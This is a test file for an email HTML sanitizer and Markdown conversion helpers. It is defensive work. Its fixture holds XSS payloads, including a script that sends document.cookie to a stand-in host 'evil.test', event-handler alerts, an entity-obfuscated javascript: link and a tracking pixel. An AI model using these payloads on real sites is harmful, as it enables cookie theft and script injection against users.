import { describe, expect, test } from 'bun:test'
import { htmlToPlainMarkdown, markdownToSafeHtml, sanitizeEmailHtml } from '../email/sanitizer'

describe('@subiza/channels HTML sanitizer & Markdown helpers', () => {
  test('strips XSS vectors, scripts, iframes, event handlers, and obfuscated javascript URIs', () => {
    const malicious = `
      <div>
        <p onclick="alert(1)">Hello <strong>world</strong></p>
        <script>fetch('https://evil.test/?c=' + document.cookie)</script>
        <iframe src="https://evil.test/frame"></iframe>
        <svg onload="alert(2)"><circle cx="10" cy="10" r="5" /></svg>
        <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(3)">Click</a>
        <a href="https://docs.subiza.xyz/guide">Docs</a>
        <img src="javascript:alert(4)" alt="bad" />
        <img src="https://cdn.subiza.xyz/logo.png" alt="Logo" width="120" height="40" />
        <img src="https://tracker.evil.test/pixel.gif" width="1" height="1" />
      </div>
    `

    const sanitized = sanitizeEmailHtml(malicious)
    expect(sanitized).not.toContain('<script')
    expect(sanitized).not.toContain('alert(')
    expect(sanitized).not.toContain('<iframe')
    expect(sanitized).not.toContain('<svg')
    expect(sanitized).not.toContain('onclick')
    expect(sanitized).not.toContain('javascript:')
    expect(sanitized).not.toContain('tracker.evil.test')
    expect(sanitized).toContain('<strong>world</strong>')
    expect(sanitized).toContain('href="https://docs.subiza.xyz/guide"')
    expect(sanitized).toContain('rel="noopener noreferrer nofollow"')
    expect(sanitized).toContain('src="https://cdn.subiza.xyz/logo.png"')
  })

  test('converts sanitized HTML to Markdown and Markdown back to safe HTML', () => {
    const html =
      '<p>Hello <b>team</b>,</p><p>See <a href="https://subiza.xyz" rel="noopener noreferrer nofollow" target="_blank">Subiza</a></p>'
    const md = htmlToPlainMarkdown(html)
    expect(md).toContain('Hello team,')
    expect(md).toContain('[Subiza](https://subiza.xyz)')

    const rendered = markdownToSafeHtml(
      'Hi **Alex**, check `status` at [Docs](https://subiza.xyz) and <script>bad()</script>'
    )
    expect(rendered).toContain('<strong>Alex</strong>')
    expect(rendered).toContain('status')
    expect(rendered).toContain('href="https://subiza.xyz"')
    expect(rendered).toContain('color:#926E1C')
    expect(rendered).toContain('background:#F4F4F5')
    expect(rendered).not.toContain('<script>')
  })
})
